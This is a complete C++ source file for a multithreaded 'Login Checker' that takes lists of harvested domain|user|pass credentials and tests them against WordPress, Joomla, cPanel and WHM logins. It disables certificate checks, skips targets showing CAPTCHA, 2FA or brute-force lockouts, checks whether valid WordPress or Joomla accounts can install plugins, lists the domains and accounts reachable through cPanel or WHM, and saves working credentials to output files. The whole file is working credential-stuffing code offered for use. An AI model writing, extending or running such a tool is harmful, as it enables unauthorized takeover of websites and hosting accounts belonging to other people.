// checker.cpp - Login Checker: WordPress | Joomla | cPanel | WHM
// Build: g++ -std=c++17 -O2 -pthread -o checker checker.cpp -lcurl
//
// Input format (dari extractor):
//   WP      : domain/wp-login.php|user|pass
//   Joomla  : domain/administrator|user|pass
//   cPanel  : domain:2083|user|pass
//   WHM     : domain:2087|user|pass
//   ALL     : [TYPE] domain...|user|pass

#include <iostream>
#include <fstream>
#include <sstream>
#include <string>
#include <vector>
#include <queue>
#include <thread>
#include <mutex>
#include <atomic>
#include <algorithm>
#include <iomanip>
#include <chrono>
#include <functional>
#include <curl/curl.h>

// ─── Colors ──────────────────────────────────────────────────────────────────
namespace C {
    const std::string R   = "\033[0m";
    const std::string B   = "\033[1m";
    const std::string WHM = "\033[38;5;51m";
    const std::string CP  = "\033[38;5;82m";
    const std::string WP  = "\033[38;5;213m";
    const std::string JM  = "\033[38;5;214m";
    const std::string OK  = "\033[38;5;46m";
    const std::string BAD = "\033[38;5;196m";
    const std::string GRY = "\033[38;5;245m";
    const std::string DK  = "\033[38;5;238m";
    const std::string YLW = "\033[38;5;220m";
    const std::string CYN = "\033[36m";
    const std::string WHT = "\033[97m";
}

// ─── Structs ─────────────────────────────────────────────────────────────────
enum class CMSType { WORDPRESS, JOOMLA, CPANEL, WHM, UNKNOWN };

struct Target {
    CMSType     type = CMSType::UNKNOWN;
    std::string host;     // clean hostname
    std::string port;     // 2083/2087 for cPanel/WHM
    std::string path;     // /wp-login.php or /administrator
    std::string user;
    std::string pass;
    std::string raw;
};

struct Result {
    Target      t;
    bool        valid       = false;
    bool        isAdmin     = false;
    bool        canPlugin   = false;    // WP: bisa add/install plugin
    std::vector<std::string> domains;  // cPanel/WHM: daftar domain
    std::string note;
};

// ─── Globals ─────────────────────────────────────────────────────────────────
std::mutex           g_printMtx;
std::mutex           g_fileMtx;
std::atomic<int>     g_checked{0};
std::atomic<int>     g_valid{0};
std::atomic<int>     g_total{0};

std::ofstream g_outWP, g_outJM, g_outCP, g_outWHM;

// ─── HTTP Client ─────────────────────────────────────────────────────────────
static size_t cbWrite(char* p, size_t sz, size_t n, std::string* out) {
    out->append(p, sz*n); return sz*n;
}
static size_t cbHeader(char* p, size_t sz, size_t n, std::string* out) {
    out->append(p, sz*n); return sz*n;
}

struct HttpResp {
    std::string body, headers;
    long        code = 0;
    std::string finalUrl;
};

class Http {
    CURL* h;
public:
    Http() {
        h = curl_easy_init();
        curl_easy_setopt(h, CURLOPT_COOKIEFILE,      "");          // enable cookies
        curl_easy_setopt(h, CURLOPT_FOLLOWLOCATION,  1L);
        curl_easy_setopt(h, CURLOPT_MAXREDIRS,       8L);
        curl_easy_setopt(h, CURLOPT_TIMEOUT,         20L);
        curl_easy_setopt(h, CURLOPT_CONNECTTIMEOUT,  10L);
        curl_easy_setopt(h, CURLOPT_SSL_VERIFYPEER,  0L);
        curl_easy_setopt(h, CURLOPT_SSL_VERIFYHOST,  0L);
        curl_easy_setopt(h, CURLOPT_USERAGENT,
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0");
        curl_easy_setopt(h, CURLOPT_WRITEFUNCTION,   cbWrite);
        curl_easy_setopt(h, CURLOPT_HEADERFUNCTION,  cbHeader);
        curl_easy_setopt(h, CURLOPT_ENCODING,        "");          // accept gzip
    }
    ~Http() { if(h) curl_easy_cleanup(h); }

    HttpResp exec(const std::string& url, bool isPost,
                  const std::string& body = "",
                  const std::string& extraHeaders = "") {
        HttpResp r;
        curl_easy_setopt(h, CURLOPT_URL,        url.c_str());
        curl_easy_setopt(h, CURLOPT_WRITEDATA,  &r.body);
        curl_easy_setopt(h, CURLOPT_HEADERDATA, &r.headers);

        struct curl_slist* hdrs = nullptr;
        hdrs = curl_slist_append(hdrs, "Accept: text/html,application/json,*/*");
        hdrs = curl_slist_append(hdrs, "Accept-Language: en-US,en;q=0.9");
        if (!extraHeaders.empty())
            hdrs = curl_slist_append(hdrs, extraHeaders.c_str());
        curl_easy_setopt(h, CURLOPT_HTTPHEADER, hdrs);

        if (isPost) {
            curl_easy_setopt(h, CURLOPT_POST,       1L);
            curl_easy_setopt(h, CURLOPT_POSTFIELDS, body.c_str());
            curl_easy_setopt(h, CURLOPT_POSTFIELDSIZE, (long)body.size());
        } else {
            curl_easy_setopt(h, CURLOPT_HTTPGET, 1L);
        }

        curl_easy_perform(h);
        curl_easy_getinfo(h, CURLINFO_RESPONSE_CODE, &r.code);
        char* fu = nullptr;
        curl_easy_getinfo(h, CURLINFO_EFFECTIVE_URL, &fu);
        if (fu) r.finalUrl = fu;

        curl_slist_free_all(hdrs);
        return r;
    }

    HttpResp get (const std::string& url) { return exec(url, false); }
    HttpResp post(const std::string& url, const std::string& body,
                  const std::string& hdr = "") { return exec(url, true, body, hdr); }

    void setBasicAuth(const std::string& u, const std::string& p) {
        curl_easy_setopt(h, CURLOPT_HTTPAUTH,   CURLAUTH_BASIC);
        curl_easy_setopt(h, CURLOPT_USERPWD,    (u+":"+p).c_str());
    }
    void clearAuth() {
        curl_easy_setopt(h, CURLOPT_HTTPAUTH,   CURLAUTH_NONE);
        curl_easy_setopt(h, CURLOPT_USERPWD,    nullptr);
    }
    void setCookie(const std::string& c) {
        curl_easy_setopt(h, CURLOPT_COOKIE, c.c_str());
    }

    // URL encode using curl
    std::string encode(const std::string& s) {
        char* e = curl_easy_escape(h, s.c_str(), (int)s.size());
        std::string r = e ? e : s;
        curl_free(e);
        return r;
    }
};

// ─── Helpers ─────────────────────────────────────────────────────────────────
std::string toLower(std::string s) {
    std::transform(s.begin(), s.end(), s.begin(), ::tolower);
    return s;
}

// Extract substring between two markers
std::string between(const std::string& src,
                    const std::string& before, const std::string& after,
                    size_t start = 0) {
    size_t a = src.find(before, start);
    if (a == std::string::npos) return "";
    a += before.size();
    size_t b = src.find(after, a);
    if (b == std::string::npos) return "";
    return src.substr(a, b - a);
}

bool contains(const std::string& s, const std::string& q) {
    return s.find(q) != std::string::npos;
}

// Extract Joomla CSRF token
// Pattern: <input type="hidden" name="TOKENNAME" value="1">
std::string joomlaToken(const std::string& html) {
    // Joomla token is a 32-char hex md5 name with value="1"
    size_t pos = 0;
    while (true) {
        size_t a = html.find("name=\"", pos);
        if (a == std::string::npos) break;
        a += 6;
        size_t b = html.find("\"", a);
        if (b == std::string::npos) break;
        std::string name = html.substr(a, b-a);
        pos = b + 1;
        if (name.size() == 32) {
            // check if value="1"
            size_t vp = html.find("value=\"", b);
            if (vp != std::string::npos && vp < b+50) {
                std::string val = between(html, "value=\"", "\"", b);
                if (val == "1") return name;
            }
        }
    }
    return "";
}

// Extract values of a JSON key array:  "key":["v1","v2",...]
std::vector<std::string> jsonStrArray(const std::string& json, const std::string& key) {
    std::vector<std::string> out;
    std::string kp = "\"" + key + "\"";
    size_t kpos = json.find(kp);
    if (kpos == std::string::npos) return out;
    size_t arrStart = json.find('[', kpos + kp.size());
    if (arrStart == std::string::npos) return out;
    size_t arrEnd = json.find(']', arrStart);
    if (arrEnd == std::string::npos) return out;
    std::string arr = json.substr(arrStart, arrEnd - arrStart);
    size_t p = 0;
    while (true) {
        size_t q1 = arr.find('"', p);
        if (q1 == std::string::npos) break;
        size_t q2 = arr.find('"', q1+1);
        if (q2 == std::string::npos) break;
        out.push_back(arr.substr(q1+1, q2-q1-1));
        p = q2 + 1;
    }
    return out;
}

// Extract all values of a JSON key (repeated key like "domain":"xxx")
std::vector<std::string> jsonAllValues(const std::string& json, const std::string& key) {
    std::vector<std::string> out;
    std::string kp = "\"" + key + "\":\"";
    size_t pos = 0;
    while (true) {
        size_t a = json.find(kp, pos);
        if (a == std::string::npos) break;
        a += kp.size();
        size_t b = json.find('"', a);
        if (b == std::string::npos) break;
        out.push_back(json.substr(a, b-a));
        pos = b + 1;
    }
    return out;
}

// ─── Security Block Detection ────────────────────────────────────────────────
// Return true jika response mengandung security challenge — harus dianggap FAIL
bool isSecurityBlocked(const std::string& body, const std::string& headers = "") {
    std::string bl = toLower(body);
    std::string hl = toLower(headers);

    // cPanel security code / cPHulk brute force protection
    if (contains(bl, "enter the security code"))  return true;
    if (contains(bl, "security code"))            return true;
    if (contains(bl, "cphulk"))                   return true;
    if (contains(bl, "too many login"))           return true;
    if (contains(bl, "too many failed"))          return true;
    if (contains(bl, "your ip has been blocked")) return true;
    if (contains(bl, "ip has been blocked"))      return true;
    if (contains(bl, "blocked by cphulk"))        return true;

    // Two-Factor / OTP
    if (contains(bl, "two-factor"))               return true;
    if (contains(bl, "two factor"))               return true;
    if (contains(bl, "2fa"))                      return true;
    if (contains(bl, "authentication code"))      return true;
    if (contains(bl, "authenticator"))            return true;
    if (contains(bl, "verification code"))        return true;
    if (contains(bl, "verify your identity"))     return true;
    if (contains(bl, "one-time password"))        return true;
    if (contains(bl, "one time password"))        return true;
    if (contains(bl, "totp"))                     return true;

    // CAPTCHA
    if (contains(bl, "captcha"))                  return true;
    if (contains(bl, "recaptcha"))                return true;
    if (contains(bl, "i am not a robot"))         return true;

    // Account / IP locked
    if (contains(bl, "login security"))           return true;
    if (contains(bl, "security question"))        return true;
    if (contains(bl, "account is locked"))        return true;
    if (contains(bl, "account locked"))           return true;
    if (contains(bl, "temporarily locked"))       return true;
    if (contains(bl, "rate limit"))               return true;

    // Header redirect ke halaman security
    if (contains(hl, "location: /security"))      return true;
    if (contains(hl, "location: /verify"))        return true;
    if (contains(hl, "/cpsess") &&
        contains(bl, "security"))                 return true;

    return false;
}

// ─── Checkers ────────────────────────────────────────────────────────────────

Result checkWordPress(const Target& t) {
    Result r; r.t = t;

    Http http;
    std::string loginPath = t.path.empty() ? "/wp-login.php" : t.path;
    // Normalize — jika path bukan wp-login, arahkan ke sana
    if (contains(loginPath, "wp-admin") && !contains(loginPath, "wp-login")) {
        size_t adminPos = loginPath.find("/wp-admin");
        loginPath = loginPath.substr(0, adminPos) + "/wp-login.php";
    }

    std::string postData = "log="     + http.encode(t.user) +
                           "&pwd="    + http.encode(t.pass) +
                           "&wp-submit=Log+In"
                           "&redirect_to=%2Fwp-admin%2F"
                           "&testcookie=1";

    http.setCookie("wordpress_test_cookie=WP+Cookie+check");

    // Coba https dulu, fallback ke http
    for (const std::string& scheme : {"https://", "http://"}) {
        std::string base     = scheme + t.host;
        std::string loginUrl = base + loginPath;

        auto resp = http.post(loginUrl, postData,
                    "Content-Type: application/x-www-form-urlencoded");

        bool loggedIn = contains(resp.finalUrl, "/wp-admin") ||
                        contains(resp.body, "id=\"wpadminbar\"") ||
                        contains(resp.body, "wp-admin/post-new") ||
                        contains(resp.body, "adminmenu");

        if (!loggedIn) continue;
        r.valid = true;

        // Check admin dashboard
        auto dash = http.get(base + "/wp-admin/");
        r.isAdmin = contains(dash.body, "adminmenu") ||
                    contains(dash.body, "Dashboard");

        // Check bisa install/add plugin
        auto plug = http.get(base + "/wp-admin/plugins.php");
        r.canPlugin = contains(plug.body, "upload-plugin") ||
                      contains(plug.body, "plugin-install-tab") ||
                      contains(plug.body, "add-new-h2") ||
                      contains(plug.body, "plugin-install.php");
        break;
    }

    if (r.valid) {
        r.note = r.canPlugin ? "ADMIN+PLUGIN" :
                 r.isAdmin   ? "ADMIN" : "USER";
    }
    return r;
}

Result checkJoomla(const Target& t) {
    Result r; r.t = t;

    Http http;
    std::string adminPath = t.path.empty() ? "/administrator" : t.path;
    // Normalize: ambil sampai /administrator saja
    size_t ap = adminPath.find("/administrator");
    if (ap != std::string::npos) adminPath = adminPath.substr(ap);
    else adminPath = "/administrator";

    for (const std::string& scheme : {"https://", "http://"}) {
        std::string base      = scheme + t.host;
        std::string adminUrl  = base + adminPath + "/index.php";

        // GET login page → ambil CSRF token
        auto loginPage = http.get(adminUrl);
        if (loginPage.code == 0) continue;

        std::string token = joomlaToken(loginPage.body);

        std::string postData = "username=" + http.encode(t.user) +
                               "&passwd="  + http.encode(t.pass) +
                               "&option=com_login&task=login"
                               "&return=aW5kZXgucGhw";
        if (!token.empty()) postData += "&" + token + "=1";

        auto resp = http.post(adminUrl, postData,
                    "Content-Type: application/x-www-form-urlencoded");

        // Cek berhasil login ke admin
        bool loggedIn = (contains(resp.finalUrl, "administrator") &&
                         !contains(resp.finalUrl, "task=login")) ||
                        contains(resp.body, "com_cpanel") ||
                        contains(resp.body, "mod-menu") ||
                        contains(resp.body, "sidebar-wrapper");

        if (!loggedIn) continue;
        r.valid   = true;
        r.isAdmin = true;

        // Cek super admin (bisa manage plugins/extensions)
        auto ext = http.get(base + adminPath + "/index.php?option=com_installer");
        r.canPlugin = contains(ext.body, "com_installer") &&
                      !contains(ext.body, "task=login");

        r.note = r.canPlugin ? "SUPER ADMIN" : "ADMIN";
        break;
    }
    return r;
}

Result checkCPanel(const Target& t) {
    Result r; r.t = t;

    Http http;
    std::string port = t.port.empty() ? "2083" : t.port;

    // cPanel pake https port 2083 (atau 2082 non-SSL)
    std::string scheme = (port == "2083" || port == "2082") ?
                         (port == "2083" ? "https" : "http") : "https";
    std::string base   = scheme + "://" + t.host + ":" + port;

    // Method 1: Basic Auth langsung ke UAPI
    http.setBasicAuth(t.user, t.pass);
    auto testResp = http.get(base + "/execute/DomainInfo/domains_data?format=json");

    // Cek security block DULU sebelum apapun
    if (isSecurityBlocked(testResp.body, testResp.headers)) {
        r.note = "SECURITY_BLOCK";
        return r; // FAIL — jangan dianggap valid
    }

    if (testResp.code == 200 && contains(testResp.body, "\"status\":1")) {
        r.valid   = true;
        r.isAdmin = false;

        // Parse main domain
        auto mainDom = jsonAllValues(testResp.body, "main_domain");
        for (auto& d : mainDom) if (!d.empty()) r.domains.push_back("MAIN: " + d);

        // Parse addon domains
        auto addons = jsonAllValues(testResp.body, "addon");
        for (auto& d : addons) r.domains.push_back("ADDON: " + d);

        // Parse sub domains
        auto subs = jsonAllValues(testResp.body, "sub");
        for (auto& d : subs) r.domains.push_back("SUB: " + d);

        // Fallback: get via AddonDomain API
        if (r.domains.empty()) {
            auto domResp = http.get(base +
                "/json-api/cpanel?cpanel_jsonapi_version=2"
                "&cpanel_jsonapi_module=AddonDomain"
                "&cpanel_jsonapi_func=listaddondomains");
            auto addonList = jsonAllValues(domResp.body, "domain");
            for (auto& d : addonList) r.domains.push_back("ADDON: " + d);
        }
    } else {
        // Method 2: Login via POST form
        http.clearAuth();
        std::string loginData = "user=" + http.encode(t.user) +
                                "&pass=" + http.encode(t.pass) +
                                "&goto_uri=%2F";
        auto loginResp = http.post(base + "/login/", loginData,
                         "Content-Type: application/x-www-form-urlencoded");

        // Cek security block pada response login form
        if (isSecurityBlocked(loginResp.body, loginResp.headers)) {
            r.note = "SECURITY_BLOCK";
            return r; // FAIL
        }

        if (loginResp.code == 200 &&
            (contains(loginResp.body, "cPanel") ||
             contains(loginResp.body, "cpanel_home") ||
             contains(loginResp.body, "logout"))) {
            r.valid = true;
            auto domResp = http.get(base + "/execute/DomainInfo/domains_data?format=json");
            if (!isSecurityBlocked(domResp.body) && contains(domResp.body, "\"status\":1")) {
                auto mainDom = jsonAllValues(domResp.body, "main_domain");
                for (auto& d : mainDom) r.domains.push_back("MAIN: " + d);
            }
        }
    }

    if (r.valid) {
        r.note = std::to_string(r.domains.size()) + " domain(s)";
    }
    return r;
}

Result checkWHM(const Target& t) {
    Result r; r.t = t;

    Http http;
    std::string port = t.port.empty() ? "2087" : t.port;
    // WHM: 2087 SSL, 2086 non-SSL
    std::string scheme = (port == "2087") ? "https" : "http";
    std::string base   = scheme + "://" + t.host + ":" + port;

    http.setBasicAuth(t.user, t.pass);

    // WHM JSON API: list all accounts
    auto acctResp = http.get(base + "/json-api/listaccts?api.version=1");

    // Cek security block / 2FA DULU
    if (isSecurityBlocked(acctResp.body, acctResp.headers)) {
        r.note = "SECURITY_BLOCK";
        return r; // FAIL
    }

    bool ok = acctResp.code == 200 &&
              (contains(acctResp.body, "\"status\":1") ||
               contains(acctResp.body, "\"acct\":["));

    if (!ok) {
        // Fallback: check WHM home
        auto homeResp = http.get(base + "/");

        // Cek security block pada WHM home juga
        if (isSecurityBlocked(homeResp.body, homeResp.headers)) {
            r.note = "SECURITY_BLOCK";
            return r; // FAIL
        }

        ok = homeResp.code == 200 &&
             (contains(homeResp.body, "WHM") ||
              contains(homeResp.body, "webHostManager") ||
              contains(homeResp.body, "logout"));
        if (ok) {
            acctResp = http.get(base + "/json-api/listaccts?api.version=1");
            if (isSecurityBlocked(acctResp.body, acctResp.headers)) {
                r.note = "SECURITY_BLOCK";
                return r; // FAIL
            }
        }
    }

    if (!ok) return r;

    r.valid   = true;
    r.isAdmin = true; // WHM = root level

    // Parse account domains
    auto acctDomains = jsonAllValues(acctResp.body, "domain");
    for (auto& d : acctDomains) r.domains.push_back(d);

    // Juga ambil account usernames
    auto acctUsers = jsonAllValues(acctResp.body, "user");

    r.note = std::to_string(r.domains.size()) + " account(s)";
    return r;
}

// ─── Parser ──────────────────────────────────────────────────────────────────
std::string trim(const std::string& s) {
    size_t a = s.find_first_not_of(" \t\r\n");
    if (a == std::string::npos) return "";
    return s.substr(a, s.find_last_not_of(" \t\r\n") - a + 1);
}

Target parseLine(const std::string& rawLine) {
    Target t;
    std::string line = trim(rawLine);
    if (line.empty() || line[0] == '#') return t;

    // Strip [TYPE] prefix dari all file
    CMSType forced = CMSType::UNKNOWN;
    if (line[0] == '[') {
        size_t close = line.find(']');
        if (close != std::string::npos) {
            std::string tag = toLower(line.substr(1, close-1));
            if (tag == "wordpress" || tag == "wp") forced = CMSType::WORDPRESS;
            else if (tag == "joomla")              forced = CMSType::JOOMLA;
            else if (tag == "cpanel")              forced = CMSType::CPANEL;
            else if (tag == "whm")                 forced = CMSType::WHM;
            line = trim(line.substr(close+1));
        }
    }

    // Split by first |
    size_t pipe1 = line.find('|');
    if (pipe1 == std::string::npos) return t;
    std::string domPart  = line.substr(0, pipe1);
    std::string credPart = line.substr(pipe1+1);

    // Split creds
    size_t pipe2 = credPart.find('|');
    if (pipe2 == std::string::npos) {
        t.user = credPart;
    } else {
        t.user = credPart.substr(0, pipe2);
        t.pass = credPart.substr(pipe2+1);
    }

    // Parse domain part: host:port/path or host/path
    // Check if has port (numbers before /)
    size_t colonPos = domPart.find(':');
    size_t slashPos = domPart.find('/');

    if (colonPos != std::string::npos &&
        (slashPos == std::string::npos || colonPos < slashPos)) {
        // host:port format
        t.host = domPart.substr(0, colonPos);
        std::string rest = domPart.substr(colonPos+1);
        size_t slash2 = rest.find('/');
        t.port = (slash2 != std::string::npos) ? rest.substr(0, slash2) : rest;
        if (slash2 != std::string::npos) t.path = rest.substr(slash2);
    } else if (slashPos != std::string::npos) {
        // host/path format
        t.host = domPart.substr(0, slashPos);
        t.path = domPart.substr(slashPos);
    } else {
        t.host = domPart;
    }

    // Auto-detect type jika belum diset
    if (forced != CMSType::UNKNOWN) {
        t.type = forced;
    } else {
        std::string dl = toLower(t.path);
        if (contains(dl, "wp-login") || contains(dl, "wp-admin")) t.type = CMSType::WORDPRESS;
        else if (contains(dl, "administrator"))                    t.type = CMSType::JOOMLA;
        else if (t.port=="2083" || t.port=="2082")                 t.type = CMSType::CPANEL;
        else if (t.port=="2087" || t.port=="2086")                 t.type = CMSType::WHM;
        else t.type = CMSType::UNKNOWN;
    }

    t.raw = rawLine;
    return t;
}

// ─── Output ──────────────────────────────────────────────────────────────────
std::string typeColor(CMSType tp) {
    switch(tp) {
        case CMSType::WORDPRESS: return C::WP;
        case CMSType::JOOMLA:    return C::JM;
        case CMSType::CPANEL:    return C::CP;
        case CMSType::WHM:       return C::WHM;
        default:                 return C::GRY;
    }
}
std::string typeTag(CMSType tp) {
    switch(tp) {
        case CMSType::WORDPRESS: return "[WP]";
        case CMSType::JOOMLA:    return "[JM]";
        case CMSType::CPANEL:    return "[CP]";
        case CMSType::WHM:       return "[WH]";
        default:                 return "[??]";
    }
}

void printResult(const Result& r) {
    std::lock_guard<std::mutex> lk(g_printMtx);
    const Target& t = r.t;
    std::string col = typeColor(t.type);

    if (r.valid) {
        std::cout << C::OK << "  [✓] " << C::R
                  << col << C::B << typeTag(t.type) << " " << t.host << C::R;
        if (!t.port.empty()) std::cout << C::DK << ":" << C::GRY << t.port;
        std::cout << C::DK << " | " << C::WHT << t.user
                  << C::DK << " | " << C::GRY << t.pass << C::R
                  << "  " << C::YLW << r.note << C::R << "\n";

        // Print domains untuk cPanel/WHM
        if (!r.domains.empty()) {
            int shown = 0;
            for (const auto& d : r.domains) {
                if (shown++ >= 5) { // max 5 ditampilkan di terminal
                    std::cout << C::DK << "       ... +" << (r.domains.size()-5) << " more\n" << C::R;
                    break;
                }
                std::cout << C::DK << "       → " << C::GRY << d << C::R << "\n";
            }
        }
    } else {
        std::cout << C::BAD << "  [✗] " << C::DK
                  << typeTag(t.type) << " " << t.host << C::R << "\n";
    }
}

void saveResult(const Result& r) {
    std::lock_guard<std::mutex> lk(g_fileMtx);
    if (!r.valid) return;

    const Target& t = r.t;
    std::string line;

    // Build base line
    std::string domain = t.host;
    if (!t.path.empty() && (t.type==CMSType::WORDPRESS || t.type==CMSType::JOOMLA))
        domain += t.path;
    if (!t.port.empty() && (t.type==CMSType::CPANEL || t.type==CMSType::WHM))
        domain += ":" + t.port;

    line = domain + "|" + t.user + "|" + t.pass;
    if (!r.note.empty()) line += " # " + r.note;

    switch(t.type) {
        case CMSType::WORDPRESS:
            if (g_outWP.is_open()) {
                g_outWP << line << "\n";
                // Simpan domain list jika ada
                for (auto& d : r.domains) g_outWP << "  => " << d << "\n";
            }
            break;
        case CMSType::JOOMLA:
            if (g_outJM.is_open()) g_outJM << line << "\n";
            break;
        case CMSType::CPANEL:
            if (g_outCP.is_open()) {
                g_outCP << line << "\n";
                for (auto& d : r.domains) g_outCP << "  => " << d << "\n";
            }
            break;
        case CMSType::WHM:
            if (g_outWHM.is_open()) {
                g_outWHM << line << "\n";
                for (auto& d : r.domains) g_outWHM << "  => " << d << "\n";
            }
            break;
        default: break;
    }
}

// ─── Thread Pool ─────────────────────────────────────────────────────────────
class ThreadPool {
    std::vector<std::thread>          workers;
    std::queue<std::function<void()>> tasks;
    std::mutex                        qMtx;
    std::condition_variable           cv;
    bool                              stop = false;
public:
    ThreadPool(int n) {
        for (int i = 0; i < n; i++)
            workers.emplace_back([this]{
                while(true) {
                    std::function<void()> task;
                    {
                        std::unique_lock<std::mutex> lk(qMtx);
                        cv.wait(lk, [this]{ return stop || !tasks.empty(); });
                        if (stop && tasks.empty()) return;
                        task = std::move(tasks.front());
                        tasks.pop();
                    }
                    task();
                }
            });
    }
    void push(std::function<void()> f) {
        { std::lock_guard<std::mutex> lk(qMtx); tasks.push(std::move(f)); }
        cv.notify_one();
    }
    ~ThreadPool() {
        { std::lock_guard<std::mutex> lk(qMtx); stop = true; }
        cv.notify_all();
        for (auto& w : workers) w.join();
    }
};

void printProgress() {
    std::lock_guard<std::mutex> lk(g_printMtx);
    std::cerr << "\r  " << C::DK << "Checked: " << C::WHT << g_checked
              << C::DK << "/" << C::WHT << g_total
              << C::DK << "  Valid: " << C::OK << g_valid << C::R << "   " << std::flush;
}

// ─── Main ────────────────────────────────────────────────────────────────────
int main(int argc, char* argv[]) {
    if (argc < 2) {
        std::cout << C::B << C::DK
            << "\n  ╔══════════════════════════════════════════╗\n"
            << "  ║" << C::CYN << "         LOGIN CHECKER v1.0               " << C::DK << "║\n"
            << "  ║" << C::GRY << "   WP | Joomla | cPanel | WHM             " << C::DK << "║\n"
            << "  ╚══════════════════════════════════════════╝\n" << C::R
            << "\n"
            << C::YLW << "  Usage: " << C::R << argv[0]
            << C::GRY << " <input.txt> [threads] [output_prefix]\n\n"
            << "  Input  : file hasil extractor (result_wordpress.txt, result_all.txt, dll)\n"
            << "  Threads: jumlah thread paralel (default: 10)\n"
            << "  Prefix : prefix output file (default: valid)\n\n"
            << "  Output:\n"
            << C::WP << "    valid_wordpress.txt " << C::GRY << "- WP admin + bisa add plugin\n"
            << C::JM << "    valid_joomla.txt    " << C::GRY << "- Joomla admin verified\n"
            << C::CP << "    valid_cpanel.txt    " << C::GRY << "- cPanel + list domain\n"
            << C::WHM << "    valid_whm.txt       " << C::GRY << "- WHM root + list accounts\n"
            << C::R  << "\n";
        return 1;
    }

    std::string inputFile = argv[1];
    int         threads   = (argc > 2) ? std::stoi(argv[2]) : 10;
    std::string prefix    = (argc > 3) ? argv[3] : "valid";

    // Clamp threads
    if (threads < 1)  threads = 1;
    if (threads > 50) threads = 50;

    // Open input
    std::ifstream inFile(inputFile);
    if (!inFile.is_open()) {
        std::cerr << C::BAD << "\n  [!] Tidak bisa buka: " << inputFile << C::R << "\n";
        return 1;
    }

    // Open output files
    g_outWP.open(prefix + "_wordpress.txt");
    g_outJM.open(prefix + "_joomla.txt");
    g_outCP.open(prefix + "_cpanel.txt");
    g_outWHM.open(prefix + "_whm.txt");

    // Load targets
    std::vector<Target> targets;
    std::string line;
    while (std::getline(inFile, line)) {
        Target t = parseLine(line);
        if (t.type == CMSType::UNKNOWN || t.host.empty() || t.user.empty()) continue;
        targets.push_back(t);
    }
    inFile.close();

    g_total = (int)targets.size();
    if (g_total == 0) {
        std::cerr << C::BAD << "\n  [!] Tidak ada target valid di: " << inputFile << C::R << "\n";
        return 1;
    }

    // Banner
    std::cout << C::B << C::DK
        << "\n  ╔══════════════════════════════════════════╗\n"
        << "  ║" << C::CYN << "         LOGIN CHECKER v1.0               " << C::DK << "║\n"
        << "  ╚══════════════════════════════════════════╝\n" << C::R
        << "\n"
        << C::GRY << "  File   : " << C::WHT << inputFile   << "\n"
        << C::GRY << "  Targets: " << C::WHT << g_total     << "\n"
        << C::GRY << "  Threads: " << C::WHT << threads     << "\n\n" << C::R;

    curl_global_init(CURL_GLOBAL_ALL);
    auto tStart = std::chrono::steady_clock::now();

    {
        ThreadPool pool(threads);
        for (const auto& t : targets) {
            pool.push([t]() {
                Result r;
                switch(t.type) {
                    case CMSType::WORDPRESS: r = checkWordPress(t); break;
                    case CMSType::JOOMLA:    r = checkJoomla(t);    break;
                    case CMSType::CPANEL:    r = checkCPanel(t);    break;
                    case CMSType::WHM:       r = checkWHM(t);       break;
                    default: return;
                }
                ++g_checked;
                if (r.valid) ++g_valid;
                printResult(r);
                saveResult(r);
                printProgress();
            });
        }
    } // pool destructor menunggu semua selesai

    curl_global_cleanup();

    double elapsed = std::chrono::duration<double>(
        std::chrono::steady_clock::now() - tStart).count();

    std::cerr << "\r" << std::string(60,' ') << "\r";

    std::cout << "\n" << C::DK << "  " << std::string(46,'=') << C::R << "\n"
              << C::GRY << "  Checked: " << C::WHT << g_checked << "\n"
              << C::GRY << "  Valid  : " << C::OK  << g_valid   << C::R << "\n"
              << C::GRY << "  Time   : " << C::YLW << std::fixed
              << std::setprecision(1) << elapsed << "s" << C::R << "\n"
              << C::GRY << "  Output : " << C::WHT << prefix << "_*.txt" << C::R << "\n"
              << C::DK  << "  " << std::string(46,'=') << C::R << "\n\n";

    return 0;
}
